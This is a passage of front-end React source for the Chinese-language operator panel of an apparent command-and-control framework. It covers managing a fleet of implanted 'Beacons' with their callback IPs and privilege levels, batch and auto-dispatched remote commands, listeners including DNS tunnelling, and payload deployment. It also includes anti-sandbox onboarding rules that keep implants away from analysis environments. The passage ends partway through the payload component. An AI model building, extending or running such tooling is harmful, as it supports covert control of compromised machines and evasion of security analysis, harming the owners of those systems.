  useEffect(() => {
    if (globalRowsDirty) return
    setGlobalRows((globalAuto?.tasks || []).map(task => ({
      command: task.command || task.plugin || '',
      filters: autoFilterStateFromTask(task),
    })))
  }, [globalAuto, globalRowsDirty])
  useEffect(() => {
    setDefaultGroupId(defaultGroup?.group_id || '')
  }, [defaultGroup?.group_id])

  const saveGroup = async () => {
    setGroupMsg('')
    try {
      const payload = { name: groupName.trim() || '未命名分组', beacon_ids: groupBeaconIds, batch_tasks: autoTasksFromText(groupBatchText) }
      const wasCreating = !selectedGroupId || creatingGroup
      const saved = selectedGroupId ? await action('group.update', { group_id: selectedGroupId, ...payload }) : await action('group.create', payload)
      setCreatingGroup(false)
      setSelectedGroupId(saved.id)
      setGroupMsg(wasCreating ? '分组已创建' : '分组已更新')
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const saveDefaultGroup = async (groupId) => {
    setDefaultGroupId(groupId)
    try {
      const saved = await action('group.default.set', { group_id: groupId })
      setGroupMsg(saved?.group_id
        ? `新上线 Beacon 将自动加入分组：${saved.group?.name || saved.group_id}`
        : '已关闭新上线 Beacon 自动分组')
      await refresh()
    } catch (err) {
      setGroupMsg(err.message)
      setDefaultGroupId(defaultGroup?.group_id || '')
    }
  }
  const deleteGroup = async () => {
    if (!selectedGroupId) return
    try {
      await action('group.delete', { group_id: selectedGroupId })
      setCreatingGroup(false); setSelectedGroupId(''); setGroupName(''); setGroupBeaconIds([]); setGroupBatchText(''); setGroupMsg('分组已删除')
      if (groupFilter === selectedGroupId) setGroupFilter('all')
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const batchDispatchGroup = async () => {
    if (!selectedGroupId) { setGroupMsg('请先保存分组'); return }
    try {
      const result = await action('group.batch_dispatch', { group_id: selectedGroupId, tasks: autoTasksFromText(groupBatchText) })
      setGroupMsg(`已批量下发 ${result.created.length} 个任务${result.skipped.length ? `，跳过 ${result.skipped.length} 个离线 Beacon` : ''}`)
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const toggleGroupBeacon = (id) => setGroupBeaconIds(prev => prev.includes(id) ? prev.filter(item => item !== id) : [...prev, id])

  const updateGlobalRow = (index, value) => {
    setGlobalRowsDirty(true)
    setGlobalRows(prev => prev.map((row, i) => i === index ? { ...row, command: value } : row))
  }
  const updateGlobalFilter = (index, key, value) => {
    setGlobalRowsDirty(true)
    setGlobalRows(prev => prev.map((row, i) => i === index ? { ...row, filters: { ...(row.filters || {}), [key]: value } } : row))
  }
  const addGlobalRow = () => {
    setGlobalRowsDirty(true)
    setGlobalRows(prev => [...prev, emptyAutoCommandRow()])
  }
  const removeGlobalRow = (index) => {
    setGlobalRowsDirty(true)
    setGlobalRows(prev => prev.filter((_, i) => i !== index))
  }
  const moveGlobalRow = (from, to) => {
    if (from === to || from < 0 || to < 0) return
    setGlobalRowsDirty(true)
    setGlobalRows(prev => {
      const copy = [...prev]
      const [item] = copy.splice(from, 1)
      copy.splice(to, 0, item)
      return copy
    })
  }
  const saveGlobalAuto = async () => {
    setGlobalMsg('')
    try {
      const tasks = globalRows.map(row => {
        const command = String(row?.command || '').trim()
        if (!command) return null
        const parsed = commandArgs(command, '.')
        return {
          command,
          plugin: parsed.cmd,
          args: parsed.args,
          filters: autoFilterPayload(row?.filters || {}),
        }
      }).filter(Boolean)
      const saved = await action('auto.global.set', { tasks })
      setGlobalRowsDirty(false)
      setGlobalMsg(`已保存 ${saved.tasks.length} 条全舰队自动命令；每条命令仅对满足筛选条件的 Beacon 生效`)
      await refresh()
    } catch (err) { setGlobalMsg(err.message) }
  }

  const reorderBeacon = async (sourceId, targetId) => {
    if (!sourceId || !targetId || sourceId === targetId) return
    const visibleIds = visibleBeacons.map(item => item.id)
    const sourceIndex = visibleIds.indexOf(sourceId)
    const targetIndex = visibleIds.indexOf(targetId)
    if (sourceIndex < 0 || targetIndex < 0) return
    const nextVisible = [...visibleIds]
    nextVisible.splice(sourceIndex, 1)
    nextVisible.splice(targetIndex, 0, sourceId)
    const allIds = beacons.filter(item => !item.stashed).map(item => item.id)
    const visibleSet = new Set(visibleIds)
    let pointer = 0
    const fullOrder = allIds.map(id => visibleSet.has(id) ? nextVisible[pointer++] : id)
    setFleetMsg('正在保存 Beacon 显示顺序…')
    try {
      await action('beacon.order.set', { beacon_ids: fullOrder })
      setFleetMsg('Beacon 显示顺序已保存')
      await refresh()
    } catch (err) { setFleetMsg(err.message) } finally {
      setDragBeaconId(''); setDragOverBeaconId('')
    }
  }

  const setStash = async (target, stashed) => {
    setFleetMsg('')
    try {
      await action('beacon.stash', { beacon_id: target.id, stashed })
      setFleetMsg(stashed ? `已收纳 ${target.hostname}` : `已恢复 ${target.hostname}`)
      await refresh()
    } catch (err) { setFleetMsg(err.message) }
  }
  const openNote = (target) => {
    setNoteTarget(target)
    setNoteText(target.note || '')
    setNoteError('')
  }
  const saveNote = async () => {
    if (!noteTarget) return
    setNoteBusy(true)
    try {
      await action('beacon.note', { beacon_id: noteTarget.id, note: noteText })
      setNoteTarget(null)
      await refresh()
    } catch (err) { setNoteError(err.message) } finally { setNoteBusy(false) }
  }
  const groupCandidateBeacons = useMemo(() => beacons.filter(beacon => !beacon.stashed), [beacons])
  const groupMemberBeacons = useMemo(() => groupBeaconIds.map(id => beacons.find(beacon => beacon.id === id)).filter(Boolean), [groupBeaconIds, beacons])

  return <div className="page" ref={pageRef} onScroll={onPageScroll}>
    <header className="page-head"><div><div className="eyebrow">BEACON FLEET / LOCAL CLIENT</div><h1>Beacon<span>_</span></h1><p>Beacon 舰队总控 · 心跳遥测 · 监听与载荷部署 · 插件化远程执行</p></div><button className="ghost" onClick={refresh}>刷新状态</button></header>
    <CockpitHud beacons={beacons} taskSummary={taskSummary} listeners={listeners} approvalSummary={approvalSummary} status={status} />
    <div className="metric-row">
      <div className="metric"><span>Beacon</span><strong>{visibleBeacons.length}</strong><small>{visibleBeacons.filter(b => b.status === 'online').length} online · {stashedBeacons.length} 收纳</small></div>
      <div className="metric"><span>监听器</span><strong>{status?.listeners ?? 0}</strong><small>协议插件</small></div>
      <div className="metric"><span>任务</span><strong>{Number(taskSummary?.total || 0)}</strong><small>{Number(taskSummary?.active || 0)} active</small></div>
      <div className="metric"><span>审批模式</span><strong className="small-value">{approvalModeLabel(status?.approval_mode)}</strong><small>审计开启</small></div>
    </div>
    {fleetMsg && <Banner text={fleetMsg} />}
    <Panel title={showStashed ? '收纳区' : 'Beacon'} eyebrow={showStashed ? 'STASHED BEACONS' : 'FLEET'} right={<div className="quick-buttons"><select value={groupFilter} onChange={e => setGroupFilter(e.target.value)}><option value="all">全部 Beacon</option>{groups.map(group => <option key={group.id} value={group.id}>{group.name} ({group.beacon_ids?.length || 0})</option>)}</select><button className={showStashed ? 'primary' : 'ghost'} onClick={() => setShowStashed(v => !v)}>{showStashed ? '返回 Beacon' : `收纳区 ${stashedBeacons.length}`}</button></div>} className="beacon-table">
      {showStashed ? <div className="stashed-roster">
        <div className="stashed-head"><span>收纳区</span><small>{stashedBeacons.length} BEACONS</small></div>
        <div className="table">
          <div className="tr th"><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连IP</span><span>平台</span><span>权限</span><span>协议</span><span>心跳间隔</span><span>状态</span><span>首次上线</span><span>最后心跳</span><span>操作</span><span>标记</span></div>
          {pagedStashedBeacons.map(b => <div className={`tr beac-row ${activeBeaconId === b.id ? 'beacon-active' : ''}`} key={b.id} role="button" tabIndex={0} onClick={() => openBeacon(b.id)} onKeyDown={e => e.key === 'Enter' && openBeacon(b.id)}>
            <span className="host-cell"><span className="host-line"><span>{b.hostname}</span></span>{b.note && <small>{b.note}</small>}</span>
            <span className="mono beacon-id" title={b.id}>{b.id}</span><span>{b.username || '—'}</span><span className="mono">{b.remote_ip || b.client_ip || '—'}</span><span>{b.platform}</span><span><span className={`privilege-badge privilege-${beaconPrivilegeLevel(b)}`}>{beaconPrivilegeLabel(beaconPrivilegeLevel(b))}</span></span><span>{b.protocol}</span>
            <span className="mono">{b.heartbeat_interval != null ? `${Math.round(b.heartbeat_interval)}s` : '—'}</span>
            <span><Status status={b.status} /></span><span className="mono" title={b.first_seen || ''}>{b.first_seen?.slice(0,16) || '—'}</span><span className="mono" title={b.last_seen || ''}>{heartbeatAgo(b.last_seen)}</span>
            <span className="row-actions"><BeaconIdCopyButton beaconId={b.id} /><button className="link" onClick={e => { e.stopPropagation(); openNote(b) }}>备注</button><button className="link" onClick={e => { e.stopPropagation(); setStash(b, false) }}>恢复</button></span>
            <span className="beacon-color-cell"><button type="button" className="beacon-color-swatch" style={{ backgroundColor: beaconColor(b.id) }} title="点击修改标记颜色" aria-label={`修改 ${b.hostname || b.id} 的标记颜色`} onClick={e => { e.stopPropagation(); setColorTarget(b) }} onKeyDown={e => e.stopPropagation()} onDragStart={e => e.stopPropagation()} /></span>
          </div>)}
          {!stashedBeacons.length && <div className="empty">收纳区为空</div>}
        </div>
      </div> : <div className="table">
        <div className="tr th"><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连IP</span><span>平台</span><span>权限</span><span>协议</span><span>心跳间隔</span><span>状态</span><span>首次上线</span><span>最后心跳</span><span>操作</span><span>标记</span></div>
        {pagedVisibleBeacons.map(b => <div className={`tr beac-row ${dragOverBeaconId === b.id ? 'drag-over' : ''} ${activeBeaconId === b.id ? 'beacon-active' : ''}`} key={b.id} role="button" tabIndex={0} draggable onClick={() => openBeacon(b.id)} onKeyDown={e => e.key === 'Enter' && openBeacon(b.id)} onDragStart={e => { setDragBeaconId(b.id); e.dataTransfer.effectAllowed = 'move' }} onDragOver={e => { if (dragBeaconId) { e.preventDefault(); setDragOverBeaconId(b.id) } }} onDragLeave={() => setDragOverBeaconId('')} onDrop={e => { e.preventDefault(); if (dragBeaconId) reorderBeacon(dragBeaconId, b.id) }} onDragEnd={() => { setDragBeaconId(''); setDragOverBeaconId('') }}>
          <span className="host-cell"><span className="host-line"><span className="beacon-drag-handle" title="拖动调整显示顺序">⋮⋮</span><span>{b.hostname}</span></span>{b.note && <small>{b.note}</small>}</span>
          <span className="mono beacon-id" title={b.id}>{b.id}</span><span>{b.username || '—'}</span><span className="mono">{b.remote_ip || b.client_ip || '—'}</span><span>{b.platform}</span><span><span className={`privilege-badge privilege-${beaconPrivilegeLevel(b)}`}>{beaconPrivilegeLabel(beaconPrivilegeLevel(b))}</span></span><span>{b.protocol}</span>
          <span className="mono">{b.heartbeat_interval != null ? `${Math.round(b.heartbeat_interval)}s` : '—'}</span>
          <span><Status status={b.status} /></span><span className="mono" title={b.first_seen || ''}>{b.first_seen?.slice(0,16) || '—'}</span><span className="mono" title={b.last_seen || ''}>{heartbeatAgo(b.last_seen)}</span>
          <span className="row-actions"><BeaconIdCopyButton beaconId={b.id} /><button className="link" onClick={e => { e.stopPropagation(); openNote(b) }}>备注</button><button className="link" onClick={e => { e.stopPropagation(); setStash(b, true) }}>收纳</button></span>
          <span className="beacon-color-cell"><button type="button" className="beacon-color-swatch" style={{ backgroundColor: beaconColor(b.id) }} title="点击修改标记颜色" aria-label={`修改 ${b.hostname || b.id} 的标记颜色`} onClick={e => { e.stopPropagation(); setColorTarget(b) }} onKeyDown={e => e.stopPropagation()} onDragStart={e => e.stopPropagation()} /></span>
        </div>)}
        {!visibleBeacons.length && <div className="empty">当前分组没有 Beacon。</div>}
      </div>}
      <ListPagination
        className="beacon-pagination"
        unit="个"
        currentPage={beaconCurrentPage}
        pageCount={beaconPageCount}
        pageSize={beaconPageSize}
        onPageSizeChange={setBeaconPageSize}
        pageInput={beaconPageInput}
        onPageInputChange={setBeaconPageInput}
        onJump={jumpBeaconPage}
        onPageChange={setBeaconPage}
        summary={<>{showStashed ? '收纳区' : (groupFilter !== 'all' ? '当前分组' : 'Beacon')} 第 <strong>{beaconCurrentPage}</strong> / {beaconPageCount} 页 · 共 {activeBeaconList.length} 个 · 本页 {pagedBeaconList.length} 个</>}
      />
    </Panel>

    <Panel title="分组管理" eyebrow="BEACON GROUPS" right={<span className="micro">{selectedGroupId ? `GROUP · ${groupBeaconIds.length}` : 'NEW GROUP'}</span>}>
      <div className="group-management-full">
        <div className="group-manager-top">
          <div className="group-list group-list-horizontal">
            {groups.map(group => {
              const members = (group.beacon_ids || []).map(id => beacons.find(item => item.id === id)).filter(Boolean)
              return <button key={group.id} className={`group-row ${selectedGroupId === group.id ? 'active' : ''}`} title={members.map(item => `${item.hostname} (${item.username || '—'})`).join('\n')} onClick={() => loadGroupEditor(group)}>
                <strong>{group.name}</strong>
                <small>{group.beacon_ids?.length || 0} Beacons · {(group.batch_tasks || group.auto_tasks || []).length} Batch</small>
              </button>
            })}
            {!groups.length && <div className="empty">还没有分组，点击右侧“新建分组”。</div>}
          </div>
          <div className="quick-buttons group-manager-actions">
            <button className="primary" onClick={startNewGroup}>＋ 新建分组</button>
            <button className="ghost danger" onClick={deleteGroup} disabled={!selectedGroupId}>删除分组</button>
            <button className="ghost" onClick={batchDispatchGroup} disabled={!selectedGroupId}>批量下发</button>
            <button className="primary" onClick={saveGroup}>保存分组</button>
          </div>
        </div>
        <div className="group-manager-fields">
          <label className="group-field">分组名称<input value={groupName} onChange={e => setGroupName(e.target.value)} placeholder="例如：生产区 / DMZ / 财务终端" /></label>
          <label className="group-field group-default-field">新上线 Beacon 自动加入
            <select value={defaultGroupId} onChange={e => saveDefaultGroup(e.target.value)}>
              <option value="">不自动分组</option>
              {groups.map(group => <option key={group.id} value={group.id}>{group.name}</option>)}
            </select>
          </label>
          <div className="hint">左侧为候选 Beacon，右侧为当前分组成员；两侧都支持主机名、用户名、平台、权限、状态、颜色筛选，以及每页条数、页码按钮和输入跳页。新上线自动分组只对首次出现的 Beacon 生效，之后手动移出分组不会被重复加入；分组只负责成员管理和手动批量下发，全舰队自动命令及其筛选条件在下方配置。</div>
        </div>
        <div className="group-dual-grid">
          <BeaconDualList side="candidate" title="候选 Beacon" items={groupCandidateBeacons} selectedIds={groupBeaconIds} colorFor={beaconColor} onAdd={toggleGroupBeacon} onSetColor={setColorTarget} />
          <BeaconDualList side="member" title="当前成员" items={groupMemberBeacons} selectedIds={groupBeaconIds} colorFor={beaconColor} onRemove={toggleGroupBeacon} onSetColor={setColorTarget} />
        </div>
        <label className="group-field group-batch-field">批量下发命令（每行一条）<textarea value={groupBatchText} onChange={e => setGroupBatchText(e.target.value)} placeholder={"pwd\nls /tmp\nwhoami"} /></label>
        {groupMsg && <div className="banner info">{groupMsg}</div>}
      </div>
    </Panel>

    <div className="file-section-gap" />

    <Panel title="自动命令管理" eyebrow="GLOBAL AUTO / FILTERED BEACONS" right={<div className="quick-buttons"><span className="micro">{globalRowsDirty ? 'UNSAVED' : 'CONDITIONAL AUTO'}</span></div>}>
      <div className="global-auto-editor">
        <div className="hint">全舰队自动命令在 Beacon 重新上线时按顺序串行执行；每条命令只在匹配其筛选条件时执行。可组合平台、权限、用户名、主机名和协议条件，选择“全部”或留空表示不限制。用户名和主机名支持逗号分隔及 * 通配符。</div>
        <div className="global-auto-list">
          {globalRows.map((row, index) => <div className={`global-auto-item ${dragIndex === index ? 'dragging' : ''}`} key={`global-${index}`} draggable onDragStart={() => setDragIndex(index)} onDragEnd={() => setDragIndex(-1)} onDragOver={e => e.preventDefault()} onDrop={() => { moveGlobalRow(dragIndex, index); setDragIndex(-1) }}>
            <div className="global-auto-row">
              <span className="drag-handle" title="上下拖动排序">⋮⋮</span>
              <input value={row.command || ''} onChange={e => updateGlobalRow(index, e.target.value)} placeholder="例如：pwd、ls /tmp、exec id" />
              <button className="ghost" onClick={() => moveGlobalRow(index, Math.max(0, index - 1))} disabled={index === 0}>↑</button>
              <button className="ghost" onClick={() => moveGlobalRow(index, Math.min(globalRows.length - 1, index + 1))} disabled={index === globalRows.length - 1}>↓</button>
              <button className="ghost danger" onClick={() => removeGlobalRow(index)}>×</button>
            </div>
            <div className="global-auto-filters">
              <label>平台<select value={row.filters?.platform || 'all'} onChange={e => updateGlobalFilter(index, 'platform', e.target.value)}><option value="all">全部平台</option><option value="linux">Linux</option><option value="windows">Windows</option></select></label>
              <label>权限<select value={row.filters?.privilege || 'all'} onChange={e => updateGlobalFilter(index, 'privilege', e.target.value)}>{AUTO_PRIVILEGE_OPTIONS.map(([value, label]) => <option key={value} value={value}>{label}</option>)}</select></label>
              <label>用户名<input value={row.filters?.username || ''} onChange={e => updateGlobalFilter(index, 'username', e.target.value)} placeholder="root, admin*" /></label>
              <label>主机名<input value={row.filters?.hostname || ''} onChange={e => updateGlobalFilter(index, 'hostname', e.target.value)} placeholder="web-*, db-01" /></label>
              <label>协议<select value={row.filters?.protocol || 'all'} onChange={e => updateGlobalFilter(index, 'protocol', e.target.value)}><option value="all">全部协议</option><option value="tcp">tcp</option><option value="udp">udp</option><option value="http">http</option><option value="https">https</option><option value="dns">dns</option></select></label>
            </div>
          </div>)}
          {!globalRows.length && <div className="empty">还没有全舰队自动命令</div>}
        </div>
        <div className="modal-actions"><button className="ghost" onClick={addGlobalRow}>＋ 添加命令</button><button className="primary" onClick={saveGlobalAuto}>保存自动命令</button></div>
        {globalMsg && <div className="banner info">{globalMsg}</div>}
      </div>
    </Panel>

    {colorTarget && <div className="modal-back" onClick={() => setColorTarget(null)}><div className="modal beacon-color-modal" onClick={e => e.stopPropagation()}>
      <div className="modal-head"><div><div className="eyebrow">BEACON MARKER COLOR</div><h2>标记颜色</h2><p className="micro">{colorTarget.hostname || colorTarget.id} · {colorTarget.id}</p></div><button className="ghost" onClick={() => setColorTarget(null)}>关闭</button></div>
      <div className="beacon-color-body">
        <div className="beacon-color-current"><span style={{ backgroundColor: beaconColor(colorTarget.id) }} /><div><small>当前颜色</small><code>{beaconColor(colorTarget.id)}</code></div></div>
        <div className="beacon-color-grid">{BEACON_MARKER_COLORS.map(item => <button type="button" key={item.value} className={`beacon-color-choice ${String(beaconColor(colorTarget.id)).toLowerCase() === item.value.toLowerCase() ? 'active' : ''}`} style={{ backgroundColor: item.value }} title={item.name} aria-label={item.name} onClick={() => setBeaconColor(colorTarget.id, item.value)} />)}</div>
        <div className="beacon-color-custom"><span>自定义颜色</span><input type="color" value={beaconColor(colorTarget.id)} onChange={e => setBeaconColor(colorTarget.id, e.target.value)} aria-label="自定义标记颜色" /><code>{beaconColor(colorTarget.id)}</code></div>
        <div className="hint">颜色保存在当前浏览器。进入 Beacon 后列表行会变为黄色，返回列表仍保持黄色，直到你进入另一个 Beacon；此时上一个 Beacon 会恢复成它原本的标记颜色。</div>
      </div>
      <div className="modal-actions"><button className="ghost" onClick={() => resetBeaconColor(colorTarget.id)}>恢复默认灰色</button><button className="primary" onClick={() => setColorTarget(null)}>完成</button></div>
    </div></div>}
    {noteTarget && <div className="modal-back"><div className="modal beacon-note-modal"><div className="modal-head"><div><div className="eyebrow">BEACON NOTE</div><h2>{noteTarget.hostname}</h2><p className="micro">{noteTarget.id}</p></div><button className="ghost" onClick={() => setNoteTarget(null)}>关闭</button></div><div className="note-modal-body">{noteError && <div className="banner error">{noteError}</div>}<textarea value={noteText} onChange={e => setNoteText(e.target.value)} placeholder="记录这个 Beacon 是什么主机、什么业务、什么用途、注意事项……" autoFocus /></div><div className="modal-actions"><button className="ghost" onClick={() => setNoteTarget(null)}>取消</button><button className="primary" onClick={saveNote} disabled={noteBusy}>{noteBusy ? '保存中…' : '保存备注'}</button></div></div></div>}
  </div>
}

function Deployment({ protocols, listeners, refresh }) {
  return <div className="page deployment-page">
    <header className="page-head"><div><div className="eyebrow">DEPLOYMENT BAY</div><h1>监听与载荷<span>_</span></h1><p>监听器和载荷工坊集中在一个部署页面中，完成从传输入口到 Beacon 载荷生成的完整链路。</p></div></header>
    <div className="deploy-stack">
      <Listeners protocols={protocols} listeners={listeners} refresh={refresh} embedded />
      <Payloads listeners={listeners} embedded />
      <Onboarding embedded />
    </div>
  </div>
}

function Listeners({ protocols, listeners, refresh, embedded = false }) {
  const [confirm, confirmModal] = useConfirm()
  const [form, setForm] = useState({ protocol: 'udp', host: '0.0.0.0', port: 19000, public_host: '', dns_domain: '', dns_resolver: '', dns_resolver_port: 53 })
  const [tlsCn, setTlsCn] = useState('localhost')
  const [msg, setMsg] = useState('')
  const create = async (e) => {
    e.preventDefault()
    try { await action('listener.create', { protocol: form.protocol, host: form.host, port: Number(form.port), public_host: form.public_host, options: form.protocol === 'dns' ? { dns_domain: form.dns_domain.trim(), dns_resolver: form.dns_resolver.trim(), dns_resolver_port: Number(form.dns_resolver_port || 53) } : {} }); setMsg('监听器已创建'); await refresh() } catch (err) { setMsg(err.message) }
  }
  const generateTls = async () => {
    setMsg('')
    try {
      const result = await action('tls.self_signed', { common_name: tlsCn.trim() || 'localhost' })
      setMsg(`HTTPS CA+叶证书已生成 · CA ${result.ca_cert || ''} · 叶 ${result.cert || ''} · SHA256 ${String(result.fingerprint_sha256 || '').slice(0, 16)}…`)
    } catch (err) { setMsg(err.message) }
  }

  const stop = async (id) => { try { await action('listener.stop', { listener_id: id }); await refresh() } catch (err) { setMsg(err.message) } }
  const start = async (id) => { try { await action('listener.start', { listener_id: id }); setMsg('监听器已启动'); await refresh() } catch (err) { setMsg(err.message) } }
  const restart = async (id) => { try { await action('listener.restart', { listener_id: id }); setMsg('监听器已重启'); await refresh() } catch (err) { setMsg(err.message) } }
  const remove = async (id) => {
    if (!(await confirm('确认移除该监听器？'))) return
    try { await action('listener.remove', { listener_id: id }); setMsg('监听器已移除'); await refresh() } catch (err) { setMsg(err.message) }
  }
  const body = <><div className="two-col narrow-left">
    <Panel title="创建监听器" eyebrow="LISTENER FACTORY">
      <form className="form" onSubmit={create}>
        <label>协议<select value={form.protocol} onChange={e => setForm({ ...form, protocol: e.target.value })}>{protocols.filter(p => !p.disabled).map(p => <option key={p.protocol} value={p.protocol}>{p.protocol} — {p.name}</option>)}</select></label>
        <label>绑定地址<input value={form.host} onChange={e => setForm({ ...form, host: e.target.value })} /></label>
        <label>绑定端口<input type="number" value={form.port} onChange={e => setForm({ ...form, port: e.target.value })} /></label>
        <label>公网 / 回连地址<input value={form.public_host} onChange={e => setForm({ ...form, public_host: e.target.value })} placeholder="留空自动检测本机 IP" /></label>
        {form.protocol === 'dns' && <><label>DNS 域名<input value={form.dns_domain} onChange={e => setForm({ ...form, dns_domain: e.target.value })} placeholder="例如 tunnel.example.com" /></label><label>客户端 DNS 解析器（可选）<input value={form.dns_resolver} onChange={e => setForm({ ...form, dns_resolver: e.target.value })} placeholder="留空使用系统 resolv.conf" /></label><label>DNS 解析器端口<input type="number" value={form.dns_resolver_port} onChange={e => setForm({ ...form, dns_resolver_port: e.target.value })} /></label></>}
        <label>HTTPS 证书 CN / 域名（可选）<input value={tlsCn} onChange={e => setTlsCn(e.target.value)} placeholder="localhost 或 listener.example.com" /></label>
        <div className="quick-buttons"><button className="primary">创建监听器</button><button type="button" className="ghost" onClick={generateTls}>生成 HTTPS CA+叶证书</button></div>
      </form>
    </Panel>
    <Panel title="已创建监听器" eyebrow="ACTIVE">
      <div className="table">
        <div className="tr th"><span>协议</span><span>绑定 → 回连</span><span>端口</span><span>状态</span><span>操作</span></div>
        {listeners.map(l => <div className="tr" key={l.id}><span>{l.protocol}{l.options?.dns_domain ? ` · ${l.options.dns_domain}` : ''}</span><span>{l.host} → {l.public_host}</span><span>{l.port}</span><span><Status status={l.status} /></span><span className="quick-buttons">{['stopped', 'failed'].includes(l.status) ? <button className="link" onClick={() => start(l.id)}>启动</button> : <><button className="link" onClick={() => restart(l.id)}>重启</button><button className="link danger" onClick={() => stop(l.id)}>停止</button></>}<button className="link danger" onClick={() => remove(l.id)}>移除</button></span></div>)}
        {!listeners.length && <div className="empty">暂无监听器</div>}
      </div>
    </Panel>
  </div>{confirmModal}</>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">TRANSPORT PLUGINS</div><h2>监听器</h2></div></div>{msg && <Banner text={msg} />}{body}</section>
  return <div className="page"><header className="page-head"><div><div className="eyebrow">TRANSPORT PLUGINS</div><h1>监听器</h1><p>协议插件创建监听器；协议与端口独立配置。</p></div></header>{msg && <Banner text={msg} />}{body}</div>
}

function Onboarding({ embedded = false }) {
  const [rules, setRules] = useState([])
  const [verifierPlugins, setVerifierPlugins] = useState([])
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const emptyRule = { id: '', name: '', plugin: '', allow_pattern: '', deny_pattern: '', threshold_operator: '>=', threshold_value: '', enabled: true }
  const [draft, setDraft] = useState(emptyRule)
  const load = useCallback(async () => {
    try {
      const [r, plugins] = await Promise.all([action('onboard.rules.list'), action('plugin.list', { kind: 'server' })])
      const onboardingPlugins = (plugins || []).filter(p => (p.manifest || {}).onboarding)
      setRules(r || [])
      setVerifierPlugins(onboardingPlugins)
      setDraft(prev => ({ ...prev, plugin: prev.plugin || onboardingPlugins[0]?.name || '' }))
    } catch (err) { setMsg(err.message) }
  }, [])
  useEffect(() => { load() }, [load])
  const editRule = (rule) => setDraft({ ...emptyRule, ...rule, threshold_operator: rule.threshold_operator || '>=', threshold_value: rule.threshold_value ?? rule.min_value ?? '' })
  const resetRule = () => setDraft(emptyRule)
  const saveRule = async () => {
    if (!draft.name.trim()) { setMsg('请填写规则名称'); return }
    setBusy(true); setMsg('')
    try {
      const payload = {
        name: draft.name.trim(), plugin: draft.plugin,
        allow_pattern: draft.allow_pattern || '', deny_pattern: draft.deny_pattern || '',
        threshold_operator: draft.threshold_operator || '>=',
        threshold_value: draft.threshold_value === '' ? '' : Number(draft.threshold_value),
        enabled: !!draft.enabled,
      }
      if (draft.id) await action('onboard.rules.update', { rule_id: draft.id, ...payload })
      else await action('onboard.rules.add', payload)
      setMsg(draft.id ? '校验规则已更新' : '校验规则已添加'); resetRule(); await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteRule = async (id) => {
    try { await action('onboard.rules.delete', { rule_id: id }); if (draft.id === id) resetRule(); setMsg('校验规则已删除'); await load() }
    catch (err) { setMsg(err.message) }
  }
  const toggleRule = async (rule) => {
    try {
      await action('onboard.rules.update', { rule_id: rule.id, enabled: !rule.enabled })
      setMsg(rule.enabled ? '校验规则已停止' : '校验规则已启用')
      await load()
    } catch (err) { setMsg(err.message) }
  }
  const pluginName = (name) => verifierPlugins.find(p => p.name === name)?.display_name || name || '—'
  const body = <div className="two-col narrow-left">
    <Panel title="添加校验规则" eyebrow="ONBOARDING RULE BUILDER">
      <div className="form">
        <label>规则名称<input value={draft.name} onChange={e => setDraft({ ...draft, name: e.target.value })} placeholder="例如：沙箱环境限制" /></label>
        <label>校验插件<select value={draft.plugin} onChange={e => setDraft({ ...draft, plugin: e.target.value })}>
          {verifierPlugins.map(p => <option value={p.name} key={p.name}>{p.display_name || p.name}</option>)}
        </select></label>
        <label>允许正则（命中才允许，留空不限制）<textarea value={draft.allow_pattern} onChange={e => setDraft({ ...draft, allow_pattern: e.target.value })} placeholder="例如 ^192\\.168\\. 或 production" /></label>
        <label>拒绝正则（命中直接拒绝，留空不限制）<textarea value={draft.deny_pattern} onChange={e => setDraft({ ...draft, deny_pattern: e.target.value })} placeholder="例如 (?i)/(sandbox|sample|analysis)" /></label>
        <label>数值阈值（可选）
          <div className="threshold-row">
            <select value={draft.threshold_operator} onChange={e => setDraft({ ...draft, threshold_operator: e.target.value })}>
              <option value=">">大于 &gt;</option><option value=">=">大于等于 ≥</option>
              <option value="<">小于 &lt;</option><option value="<=">小于等于 ≤</option>
              <option value="==">等于 =</option><option value="!=">不等于 ≠</option>
            </select>
            <input type="number" value={draft.threshold_value} onChange={e => setDraft({ ...draft, threshold_value: e.target.value })} placeholder="例如 2 / 1024 / 300" />
          </div>
        </label>
        <div className="modal-actions"><button className="ghost" onClick={resetRule}>清空</button><button className="primary" onClick={saveRule} disabled={busy}>{draft.id ? '保存修改' : '添加上线校验规则'}</button></div>
      </div>
    </Panel>
    <Panel title="当前规则" eyebrow="ACTIVE PLUGIN RULES" right={<button className="ghost" onClick={load}>刷新规则</button>}>
      {msg && <Banner text={msg} />}
      <div className="table">
        <div className="tr th"><span>名称</span><span>校验插件</span><span>允许 / 拒绝</span><span>状态</span><span>操作</span></div>
        {rules.map(rule => <div className="tr" key={rule.id}>
          <span>{rule.name}</span>
          <span className="mono">{pluginName(rule.plugin)}</span>
          <span className="mono">允许：{(rule.allow_pattern || '—').slice(0, 52)}<br />拒绝：{(rule.deny_pattern || '—').slice(0, 52)}{rule.threshold_value !== undefined && rule.threshold_value !== '' ? <><br />阈值：{rule.threshold_operator || '>='} {rule.threshold_value}</> : null}</span>
          <span><Status status={rule.enabled ? 'online' : 'stopped'} /></span>
          <span className="quick-buttons"><button className="link" onClick={() => editRule(rule)}>编辑</button><button className="link" onClick={() => toggleRule(rule)}>{rule.enabled ? '停止' : '启用'}</button><button className="link danger" onClick={() => deleteRule(rule.id)}>删除</button></span>
        </div>)}
        {!rules.length && <div className="empty">没有校验规则；注册仍会执行空探针并进入 verify 阶段，随后下发 id/token，再由 online 下发正式载荷。</div>}
      </div>
    </Panel>
  </div>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">ONLINE VERIFICATION PLUGIN</div><h2>上线校验</h2></div></div>{body}</section>
  return <div className="page onboarding-page"><header className="page-head"><div><div className="eyebrow">ONLINE VERIFICATION PLUGIN</div><h1>上线校验<span>_</span></h1><p>注册载荷上线前执行动态反沙箱与运行环境校验。</p></div><button className="ghost" onClick={() => { void load(); void loadGroups() }}>刷新</button></header>{body}</div>
}

function Payloads({ listeners, embedded = false }) {
  const paneActive = usePaneActive()
  const [listenerId, setListenerId] = useState(listeners[0]?.id || '')
  const [payloadType, setPayloadType] = useState('registration')
